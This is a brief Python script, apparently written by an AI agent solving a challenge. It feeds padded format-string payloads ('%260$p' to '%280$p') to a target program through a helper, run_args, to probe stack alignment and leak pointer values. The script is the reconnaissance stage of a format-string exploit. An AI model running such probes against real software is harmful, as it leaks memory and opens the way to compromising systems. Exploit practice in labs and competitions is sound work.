#!/usr/bin/env python3
import sys

sys.path.insert(0, "/work/solve/attempt-codex-01")
from payload_runner_multi import run_args

print("=== NONCE:FMT-ALIGN-PROBE-168-CODEX-01 ===")
for fmtpad in range(0, 8):
    fmt = (b"X" * fmtpad) + b"." + b".".join(f"%{i}$p".encode() for i in range(260, 281))
    extras = [b"ABCDEF", b"", b"GHIJKL", b""]
    rc, out, err = run_args([fmt] + extras)
    print(f"=== fmtpad={fmtpad} rc={rc} ===")
    print(out.decode("latin-1", "replace"))
